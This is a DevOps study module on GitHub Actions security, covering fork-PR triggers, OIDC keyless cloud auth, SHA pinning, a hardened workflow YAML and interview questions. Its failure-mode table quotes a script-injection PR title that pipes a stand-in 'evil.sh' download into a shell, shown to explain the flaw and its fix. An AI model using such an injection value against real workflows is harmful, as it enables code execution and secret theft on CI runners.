---
module: "DevOps"
topic: "GitHub Actions"
subtopic: "Module overview"
prerequisites: ["../06_Jenkins/README.md"]
difficulty: "intermediate"
tags: [github-actions, workflows, ci-cd, secrets, reusable-workflows, security, oidc, runners]
status: "unread"
---

# GitHub Actions

GitHub Actions couples CI/CD automation directly to GitHub repository events (`push`, `pull_request`, `workflow_call`) and GitHub's OIDC identity issuer. While YAML workflows eliminate maintaining Jenkins infrastructure, their tight privilege bindings create sharp supply-chain hazards when triggers (`pull_request_target`), third-party action versions (`@v4` mutable tags vs immutable 40-char SHAs), or self-hosted runners are misconfigured.

```mermaid
flowchart LR
    A["git push / PR"] -->|"event trigger"| B["GitHub Actions Runner"]
    B --> C["Job: lint & test (permissions: contents read)"]
    C -->|"needs: test"| D["Job: build & OIDC deploy"]
    D -->|"Signed JWT (sub + repo + env)"| E["AWS / Azure / GCP STS"]
    E -->|"15-min Scoped Token"| F["Push ECR & Update Cluster"]
```

## 1. The Problem & Intuition

Most GitHub Actions breaches do not come from firewall exploits — they come from trusting defaults inside `.github/workflows/`. By default, teams leave broad `GITHUB_TOKEN` permissions enabled, copy `@main` or `@v3` tags from random marketplace actions (allowing an upstream maintainer compromise to steal org secrets automatically), or run `pull_request_target` on fork code — handing arbitrary external attackers full write tokens and production cloud secrets in a single PR!

## 2. First-Principles Mechanics

- **Security Boundary Between `pull_request` vs. `pull_request_target`:** `pull_request` from a public fork runs inside a sandboxed read-only context **without access to repo secrets** and using the *fork's* workflow YAML. `pull_request_target` runs using the **base repo's workflow and credentials** — safe *only* if you never check out and execute untrusted fork code (`actions/checkout` with PR head)!
- **Keyless Cloud Auth via OIDC Federation:** Instead of exporting static `AWS_ACCESS_KEY_ID` secrets into GitHub Settings, set `permissions: { id-token: write }`. GitHub mints a short-lived cryptographic JWT proving exact `repository`, `ref`, and `environment` (`environment: production`), which AWS IAM / GCP Workload Identity / Entra ID swaps directly for temporary STS credentials via `AssumeRoleWithWebIdentity`.
- **SHA Pinning & Least-Privilege `GITHUB_TOKEN`:** Semantic tags (`@v4`) are mutable Git pointers; pin external actions to full immutable 40-character commit SHAs (`# v4.2.2`) updated via Dependabot, and set top-level `permissions: read-all` / `contents: read`, elevating write scopes strictly per-job.
- **Reusable Workflows (`on: workflow_call`):** Centralizes blessed CI/CD pipelines ("golden paths") in one platform repo so product teams invoke versioned build/scan/deploy jobs cleanly without duplicating YAML.

| Security Control | Vulnerable Default | Hardened Standard | Risk Eliminated |
|---|---|---|---|
| **Third-party Actions** | `uses: foo/bar@v2` (mutable tag) | `uses: foo/bar@<40-char-sha> # v2.1` | Upstream account takeover injecting credential stealers |
| **Token Scope** | Default broad read/write `GITHUB_TOKEN` | Job-level `permissions: { contents: read }` | Compromised test step pushing tags/code to `main` |
| **Cloud Auth** | Long-lived IAM keys in GitHub Secrets | **OIDC (`id-token: write`)** scoped by repo+env | Permanent key leak if workflow/secret compromised |
| **Fork PR Builds** | `pull_request_target` + checking out PR code | Plain `pull_request` + `environment:` gate for deploys | Arbitrary external PR stealing secrets cleanly |

## 3. Worked Numerical / Trace Example

Trace an **OIDC JWT verification & breach-prevention scenario** across AWS IAM + GitHub Actions:
Suppose organization `acme` locks role `arn:aws:iam::111122223333:role/prod-eks-deploy` with IAM trust condition:
- `token.actions.githubusercontent.com:aud == "sts.amazonaws.com"`
- `token.actions.githubusercontent.com:sub == "repo:acme/orders-api:environment:production"`
Now trace two runs:
1. **Legitimate deploy on `main`:** Workflow passes `test` job, triggers `deploy` pinned to `environment: production` (requiring 1 human reviewer approval). GitHub issues JWT with `"sub": "repo:acme/orders-api:environment:production"`. AWS STS validates signature against GitHub JWKS and returns **15-minute** scoped STS credentials.
2. **Malicious fork PR or feature branch edit:** Attacker pushes a modified deploy step to branch `feat/test-secrets`. Even if `id-token: write` runs on that branch, GitHub signs `"sub": "repo:acme/orders-api:ref:refs/heads/feat/test-secrets"`. AWS IAM `StringEquals` rejects the exact `sub` claim instantaneously with `403 AccessDenied` — zero secrets leaked, zero manual key rotation needed!

## 4. Minimal Configuration Pattern

Hardened GitHub Actions CI/CD workflow with pinned SHA actions, job-scoped `permissions`, concurrency cancellation, and keyless OIDC deploy:

```yaml
name: CI/CD Pipeline

on:
  push:
    branches: [main]
  pull_request:
    branches: [main]

permissions:
  contents: read   # Least-privilege global baseline

concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.ref != 'refs/heads/main' }}

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: actions/setup-python@a26af69be951a213d495a4c3e4e4062e16a87728 # v5.6.0
        with:
          python-version: "3.12"
          cache: "pip"
      - run: pip install -r requirements.txt && pytest -q

  deploy:
    needs: test
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    environment: production
    permissions:
      contents: read
      id-token: write   # Elevated strictly on deploy job for OIDC
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: aws-actions/configure-aws-credentials@e3dd6a429d7300a6a4c196c26e071d42e0343502 # v4.0.2
        with:
          role-to-assume: arn:aws:iam::111122223333:role/prod-eks-deploy
          aws-region: us-east-1
      - run: echo "Deploying verified immutable artifact for ${{ github.sha }}"
```

## 5. Failure Modes, Edge Cases & Reality

| Failure Mode | Symptom | Root Cause | Fix |
|---|---|---|---|
| **Secret theft via `pull_request_target`** | External fork PR runs custom Makefile using prod tokens | Base workflow checked out `github.event.pull_request.head.sha` and ran code | Use `pull_request` for untrusted builds; separate privileged label/comment jobs cleanly |
| **Mutable tag compromise** | Previously safe marketplace action silently leaks `ENV` vars | Action pinned to `@v3` instead of commit SHA | Pin 40-char commit SHA; audit with `zizmor` / StepSecurity Harden-Runner |
| **Persistent self-hosted runner poisoning** | PR #1 drops malware binary or cached creds harvested by PR #2 | Long-lived VM runner reused across jobs without OS cleanup | Run ephemeral containers via **Actions Runner Controller (ARC)** on K8s (`one pod = one job`) |
| **Script injection via `${{ github.event.pull_request.title }}`** | PR title `"; curl evil.sh \| sh #` executes arbitrary bash | Untrusted PR metadata interpolated directly inside `run:` string | Pass untrusted inputs through `env:` variables quoted (`"$PR_TITLE"`), never inline `${{ }}` |

*What breaks first in practice:* **Script injection (`${{ github.event.* }}`) inside `run:` shell commands** and **reused self-hosted VM runners** on repositories accepting external or cross-team PRs.

## 6. Interview Angles

- **[Easy]** Contrast `on: push`, `on: pull_request`, and `on: pull_request_target` triggers on security and token scope.
  - *Answer:* `push` executes in the committed branch context with repository secret access for write contributors. `pull_request` runs pre-merge checks — and for external forks intentionally strips secrets and downgrades `GITHUB_TOKEN` to read-only. `pull_request_target` runs in the base branch context with write permissions and secrets, making checking out fork code a critical security hazard unless isolated cleanly.
- **[Medium]** Trace how GitHub Actions OIDC federation removes static AWS/Azure/GCP keys completely.
  - *Answer:* With `id-token: write`, the runner requests a signed OIDC JWT from GitHub containing `sub` (`repo:org/name:environment:prod`), `aud`, and `sha`. The cloud IAM provider fetches GitHub's public JWKS endpoint, verifies signature and `sub` trust conditions, and mints temporary STS credentials (`15–60 min`), eliminating long-lived secrets in GitHub Settings.
- **[Hard]** A public open-source repo needs to build fork PRs using private Docker caches and comment benchmark results back on the PR without leaking deploy secrets. Architect this safely.
  - *Answer:* Split into a two-workflow artifact pattern (`workflow_run` isolation): Workflow 1 runs cleanly under plain `on: pull_request` (zero secrets, untrusted fork code isolated inside ephemeral runner), runs tests/benchmarks, and uploads JSON results via `actions/upload-artifact` (no code!). Workflow 2 triggers `on: workflow_run: [completed]` with privileged `pull-requests: write` inside the trusted base context, validates the workflow event originated from the intended PR, downloads *only the bounded data artifact* safely parsed (never executing scripts from the artifact), and posts the PR comment.
- **Cross-questions to expect:** How do Reusable Workflows (`workflow_call`) compare with Composite Actions (`runs: using: composite`)? How does `concurrency: cancel-in-progress` prevent wasted runner minutes?
- **Trap:** Putting `${{ github.event.issue.title }}` directly inside `run: echo "..."` — bash parses injected shell metacharacters before running `echo`, turning workflow titles into remote code execution!

## 7. Takeaways & Connections

- Enforce **minimum `permissions:`**, **immutable 40-char SHA pinning**, **`env:` quoting** instead of direct `${{ github.event.* }}` shell interpolation, and **ephemeral runners (ARC)**.
- Replace static cloud keys with **OIDC federation** locked strictly to `environment: production` or `ref: refs/heads/main`.
- **Deepen:** [Reusable workflows & matrix patterns](notes/gha-reusable-workflows.md) · [Security hardening & OIDC](notes/gha-security-hardening.md) · [Interview Q&A](interview.md)
- **Next module:** [08 — GitLab CI/CD](../08_GitLab_CI/README.md)
